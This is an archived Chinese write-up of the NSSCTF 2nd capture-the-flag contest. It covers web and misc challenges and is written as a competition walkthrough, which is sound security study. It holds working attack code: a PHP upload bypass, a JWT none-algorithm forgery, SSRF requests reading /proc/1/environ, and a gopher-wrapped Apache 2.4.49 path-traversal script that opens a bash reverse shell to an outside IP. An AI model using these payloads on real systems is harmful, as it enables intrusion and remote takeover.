---
title: NSSCTF 2nd WP
author: aecous
blog_name: Prove yourself
blog_url: https://aecous.github.io/
source_url: https://aecous.github.io/2023/08/28/NSSCTF-2nd-WP
published_at: '2023-08-28'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: /. 绕过pathinfo判断，直接上传php文件，注意要url加密一下 题目很搞，测了半天导致我失去了第三题的前三血 D盘有提示 curl me flag在www.nssctf.cn/flag 然后要我用终端去curl <https://www.nssctf.cn/flag>
  单纯用curl会报错不存在，出题人牛魔酬...
license: 版权归原作者所有
content_hash: sha256:22f406ba2d385152047f8ba2a4c540537813b1fec1881a8b16b76aecec5bc75a
---

> **原文标题**：NSSCTF 2nd WP
> **作者 / 博客**：aecous（[Prove yourself](https://aecous.github.io/)）
> **原文链接**：<https://aecous.github.io/2023/08/28/NSSCTF-2nd-WP>
> **发布日期**：2023-08-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### Web

#### php签到

/. 绕过pathinfo判断，直接上传php文件，注意要url加密一下

```python
import requests
url = "http://node6.anna.nssctf.cn:28990/"
result = requests.post(url,files={"file":("%31%2e%70%68%70%2f%2e","<?php phpinfo();?>")}).content
print(result)
```

#### 2周年快乐

题目很搞，测了半天导致我失去了第三题的前三血
D盘有提示 curl me flag在[www.nssctf.cn/flag](http://www.nssctf.cn/flag)
然后要我用终端去curl <https://www.nssctf.cn/flag>
单纯用curl会报错不存在，出题人牛魔酬宾

#### MyJs

注册获取token

```json
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzZWNyZXRpZCI6MCwidXNlcm5hbWUiOiJBZWNvdXMiLCJwYXNzd29yZCI6IjEyMyIsImlhdCI6MTY5MzE0NjA3Nn0.3Wq4mpm2exS2mgqcIfHulC-unWSsBpJ7nPvhR8X_-fU
```

jwt.io解密

![image.png](./images/01.webp)

![image.png](./images/02.webp)

sid为token中的secretid，直接取数组让其报错为undefined，jwt空算法攻击导致可伪造

```javascript
const jwt = require('jsonwebtoken');
global.secrets = [];
var user = {
  secretid: [],
  username: 'nss',
  password: '1',
  "iat":1693146076
}
const secret = global.secrets[user.secretid];
var token = jwt.sign(user, secret, {algorithm: 'none'});
console.log(token);

eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzZWNyZXRpZCI6W10sInVzZXJuYW1lIjoibnNzIiwicGFzc3dvcmQiOiIxIiwiaWF0IjoxNjkzMTQ2MDc2fQ.
```

直接登录更新session，访问update路由触发原型链污染，观察可见源码中存在ejs模板渲染等，猜测可能存在ejs原型链污染rce

![image.png](./images/03.webp)

![image.png](./images/04.webp)

![image.png](./images/05.webp)

env

![image.png](./images/06.webp)

#### Mybox

```
?url=file:///proc/1/environ
结束
```

#### MyBox(revenge)

file:///app/app.py读的源码

![image.png](./images/07.webp)

明显一个SSRF的利用点，mybox替代了gopher协议
掏个不知道啥时候收集的ssrfpoc生成脚本，发个包看看内网80端口的信息

```
mybox://127.0.0.1:80/_GET%2520/index.php%2520HTTP/1.1%250D%250AHost%253A%2520127.0.0.1%253A80%250D%250AUser-Agent%253A%2520curl/7.43.0%250D%250AAccept%253A%2520%252A/%252A%250D%250AContent-Type%253A%2520application/x-www-form-urlencoded%250D%250AContent-Length%253A%25200%250D%250A%250D%250A%250D%250A
```

![image.png](./images/08.webp)

2.4.49，很明显的漏洞版本，在生成poc直接反弹shell即可

```python
import urllib
import urllib.parse
import urllib.request

def PAR_POST(path, content, host='127.0.0.1:80'):
    PAR ="POST /{} HTTP/1.1\n" \
    "Host: {}\n" \
    "User-Agent: curl/7.43.0\n" \
    "Accept: */*\n" \
    "Content-Type: application/x-www-form-urlencoded\n" \
    "Content-Length: {}\n\n" \
    "{}\n".format(path, host, len(content), content)

    print(PAR)

    NEW_PAR = urllib.parse.quote(PAR)
    NEW_PAR = NEW_PAR.replace('%0A','%0D%0A')
    res = 'gopher://127.0.0.1:80/_' + NEW_PAR
    return urllib.parse.quote(res)

a=PAR_POST("cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh","echo;bash -c 'bash -i >& /dev/tcp/43.137.36.145/3333 0>&1'")
print(a)
```

![image.png](./images/09.webp)

这题有点问题的是，ssrf打内网80端口有时候会报错，不太清楚什么情况，不过和上一题基本一样的环境，所以就直接打了

#### MyHurricane

一个tornado ssti，很少见啊,看源码waf ban了很多 () or and ‘ “ 大括号等
这群B太能卷了，给我顶下去了，那我只能半夜起来看看题了，拷打chatgpt+试验，然后就几把拿下了，不过感觉是非预期，我决定把这题留到早上7点交，我要sleep了

![image.png](./images/10.webp)

![image.png](./images/11.webp)

### Misc

#### Magic Docker

启动会删flag，拷打一下gpt

![image.png](./images/12.webp)

![image.png](./images/13.webp)

#### gift_in_qrcode

反正就是连上去自己就会把数字丢出来，输入一下就给flag了

![image.png](./images/14.webp)
